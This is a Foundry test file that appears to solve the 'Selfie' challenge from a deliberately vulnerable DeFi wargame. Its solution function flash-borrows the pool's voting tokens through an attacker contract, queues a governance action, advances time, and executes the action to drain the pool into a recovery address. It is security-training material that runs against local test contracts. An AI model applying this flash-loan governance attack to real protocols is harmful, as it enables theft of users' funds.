// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableVotes} from "../../src/DamnValuableVotes.sol";
import {SimpleGovernance} from "../../src/selfie/SimpleGovernance.sol";
import {SelfiePool} from "../../src/selfie/SelfiePool.sol";
import {AttackSelfie} from "../../src/selfie/receiver.sol";

contract SelfieChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");

    uint256 constant TOKEN_INITIAL_SUPPLY = 2_000_000e18;
    uint256 constant TOKENS_IN_POOL = 1_500_000e18;

    DamnValuableVotes token;
    SimpleGovernance governance;
    SelfiePool pool;
    AttackSelfie attacker;

    modifier checkSolvedByPlayer() {
        _;
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);

        recovery = payable(makeAddr("recovery"));

        token = new DamnValuableVotes(TOKEN_INITIAL_SUPPLY);

        governance = new SimpleGovernance(token);

        pool = new SelfiePool(token, governance);

        attacker = new AttackSelfie(
            address(pool),
            address(governance),
            address(token)
        );

        token.transfer(address(pool), TOKENS_IN_POOL);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(address(pool.token()), address(token));
        assertEq(address(pool.governance()), address(governance));
        assertEq(token.balanceOf(address(pool)), TOKENS_IN_POOL);
        assertEq(pool.maxFlashLoan(address(token)), TOKENS_IN_POOL);
        assertEq(pool.flashFee(address(token), 0), 0);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_selfie() public checkSolvedByPlayer {

        bytes memory data = abi.encode(recovery);

        pool.flashLoan(attacker, address(token), TOKENS_IN_POOL, data);

        uint256 id = attacker.actionId();

        vm.warp(block.timestamp + 2 days);

        governance.executeAction(id);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        assertEq(token.balanceOf(address(pool)), 0, "Pool still has tokens");

        assertEq(
            token.balanceOf(recovery),
            TOKENS_IN_POOL,
            "Not enough tokens in recovery account"
        );
    }
}
